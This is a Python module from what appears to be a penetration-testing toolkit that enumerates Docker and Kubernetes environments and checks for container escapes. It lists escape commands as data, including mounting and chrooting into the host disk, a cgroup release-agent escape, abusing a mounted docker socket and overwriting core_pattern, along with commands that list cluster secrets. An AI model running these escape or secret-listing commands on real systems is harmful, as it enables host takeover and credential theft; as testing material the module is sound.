import json
import shlex
import shutil
import logging
from typing import Optional

_logger = logging.getLogger(__name__)

CONTAINER_TOOLS = {
    "docker": {
        "description": "Docker container management and escape testing",
        "check": "docker",
    },
    "kubectl": {
        "description": "Kubernetes cluster management and enumeration",
        "check": "kubectl",
    },
    "trivy": {
        "description": "Container and filesystem vulnerability scanner",
        "check": "trivy",
    },
    "grype": {
        "description": "Container image vulnerability scanner (Anchore)",
        "check": "grype",
    },
    "kube_bench": {
        "description": "CIS Kubernetes benchmark scanner",
        "check": "kube-bench",
    },
    "kube_hunter": {
        "description": "Kubernetes penetration testing",
        "check": "kube-hunter",
    },
    "dockle": {
        "description": "Docker image linter for security best practices",
        "check": "dockle",
    },
    "falco": {
        "description": "Runtime security monitoring for containers (needs kernel module)",
        "check": "falco",
    },
}

DOCKER_ESCAPE_TECHNIQUES = [
    {"name": "privileged_mode", "description": "Container running with --privileged flag — access host devices", "check": "cat /proc/1/status | grep -i seccomp", "exploit": "fdisk -l; mount /dev/sda1 /mnt; chroot /mnt"},
    {"name": "cap_sys_admin", "description": "CAP_SYS_ADMIN allows namespace manipulation", "check": "cat /proc/1/status | grep CapEff", "exploit": "mount -t cgroup -o memory cgroup /tmp/cgroup; mkdir /tmp/cgroup/x; echo 1 > /tmp/cgroup/x/notify_on_release; ..."},
    {"name": "docker_socket", "description": "Docker socket mounted inside container — escape via docker CLI", "check": "ls -la /var/run/docker.sock 2>/dev/null", "exploit": "docker run -v /:/mnt --rm -it alpine chroot /mnt"},
    {"name": "mounted_host_files", "description": "Host filesystem mounted into container", "check": "mount | grep ' / '", "exploit": "ls /host; chroot /host"},
    {"name": "proc_sys_kernel", "description": "Writable /proc/sys/kernel — core_pattern exploitation", "check": "cat /proc/sys/kernel/core_pattern", "exploit": "echo '|/tmp/exploit' > /proc/sys/kernel/core_pattern"},
]


class ContainerSecurityManager:
    def __init__(self):
        self.available = {name: shutil.which(info["check"]) is not None for name, info in CONTAINER_TOOLS.items()}

    def check_tool(self, name: str) -> dict:
        info = CONTAINER_TOOLS.get(name)
        if not info:
            return {"error": f"Unknown tool: {name}"}
        return {"tool": name, "description": info["description"], "available": self.available.get(name, False)}

    def generate_enum_commands(self, target: str = "") -> list[str]:
        cmds = []
        cmds += [
            "kubectl get nodes 2>/dev/null",
            "kubectl get pods --all-namespaces 2>/dev/null",
            "kubectl get secrets --all-namespaces 2>/dev/null",
            "kubectl auth can-i --list 2>/dev/null | head -30",
            "kubectl get clusterroles 2>/dev/null | head -20",
            "kubectl get rolebindings --all-namespaces 2>/dev/null | head -20",
        ]
        cmds += [
            "docker ps 2>/dev/null",
            "docker images 2>/dev/null | head -20",
            "docker info 2>/dev/null | head -30",
        ]
        return cmds

    def generate_docker_escape_check(self) -> list[str]:
        return [
            "cat /proc/1/status 2>/dev/null | head -20",
            "mount 2>/dev/null | head -20",
            "ls -la /var/run/docker.sock 2>/dev/null",
            "ls -la /proc/1/root/ 2>/dev/null | head -10",
            "cat /proc/1/cgroup 2>/dev/null",
            "capsh --print 2>/dev/null",
            "find / -type f -name 'docker*' 2>/dev/null | head -10",
        ]


async def run_container_enum(target_context: str = "") -> str:
    from app.services.gated_exec import gated_exec, deprecated_action
    mgr = ContainerSecurityManager()
    results = {"target": target_context, "tools": {}, "enumerations": []}
    for name, info in CONTAINER_TOOLS.items():
        results["tools"][name] = mgr.check_tool(name)
    for cmd in mgr.generate_enum_commands(target_context):
        argv = cmd.replace(" 2>/dev/null", "").replace(" | head -30", "").replace(" | head -20", "").split()
        if not argv:
            continue
        if "--all-namespaces" in cmd or argv[0] not in ("kubectl", "docker"):
            dep = deprecated_action(f"{cmd}: not expressible as typed argv through the gate")
            results["enumerations"].append({
                "command": cmd, "output": dep.stderr[:500],
                "code": dep.return_code,
            })
            continue
        res = await gated_exec(argv, source="container-security", timeout=30)
        results["enumerations"].append({
            "command": cmd, "output": (res.stdout or res.stderr)[:500],
            "code": res.return_code,
        })
    return json.dumps(results, indent=2)


async def run_docker_escape_check() -> str:
    from app.services.gated_exec import gated_exec, deprecated_action
    mgr = ContainerSecurityManager()
    results = {"escape_checks": [], "techniques": DOCKER_ESCAPE_TECHNIQUES}
    for cmd in mgr.generate_docker_escape_check():
        argv = cmd.replace(" 2>/dev/null", "").replace(" | head -20", "").replace(" | head -10", "").split()
        first = argv[0] if argv else ""
        if first == "cat" and argv[1:2] in (["/proc/1/status"], ["/proc/1/cgroup"]):
            res = await gated_exec(["cat", argv[1]], source="container-security", timeout=15)
            results["escape_checks"].append({
                "command": cmd, "output": (res.stdout or res.stderr).strip()[:300],
                "code": res.return_code,
            })
            continue
        dep = deprecated_action(f"{cmd}: not expressible as typed argv through the gate")
        results["escape_checks"].append({
            "command": cmd, "output": dep.stderr.strip()[:300],
            "code": dep.return_code,
        })
    return json.dumps(results, indent=2)


async def run_k8s_audit() -> str:
    from app.services.gated_exec import gated_exec, deprecated_action
    results = {"audit": []}
    checks = [
        ("pods_privileged", "kubectl get pods --all-namespaces -o jsonpath='{.items[?(@.spec.containers[*].securityContext.privileged==true)].metadata.name}' 2>/dev/null"),
        ("pods_host_network", "kubectl get pods --all-namespaces -o jsonpath='{.items[?(@.spec.hostNetwork==true)].metadata.name}' 2>/dev/null"),
        ("pods_host_pid", "kubectl get pods --all-namespaces -o jsonpath='{.items[?(@.spec.hostPID==true)].metadata.name}' 2>/dev/null"),
        ("cluster_admin", "kubectl get clusterrolebinding -o jsonpath='{.items[?(@.roleRef.name==\"cluster-admin\")].subjects[*].name}' 2>/dev/null"),
        ("secrets_list", "kubectl get secrets --all-namespaces 2>/dev/null | head -30"),
        ("namespaces", "kubectl get namespaces 2>/dev/null"),
    ]
    for name, cmd in checks:
        argv = cmd.replace(" 2>/dev/null", "").replace(" | head -30", "").split()
        if "-o jsonpath" in cmd or "--all-namespaces" in cmd or name == "cluster_admin":
            dep = deprecated_action(f"{name}: jsonpath/all-namespaces scan is not expressible through the gate")
            results["audit"].append({"check": name, "output": dep.stderr.strip()[:300], "code": dep.return_code})
            continue
        if name == "namespaces":
            res = await gated_exec(["kubectl", "get", "namespaces"], source="container-security", timeout=30)
            results["audit"].append({"check": name, "output": (res.stdout or res.stderr).strip()[:300], "code": res.return_code})
            continue
        dep = deprecated_action(f"{name}: not expressible as typed argv through the gate")
        results["audit"].append({"check": name, "output": dep.stderr.strip()[:300], "code": dep.return_code})
    return json.dumps(results, indent=2)


def list_container_escape_techniques() -> str:
    return json.dumps(DOCKER_ESCAPE_TECHNIQUES, indent=2)


def list_container_tools() -> str:
    mgr = ContainerSecurityManager()
    return json.dumps({name: mgr.check_tool(name) for name in CONTAINER_TOOLS}, indent=2)
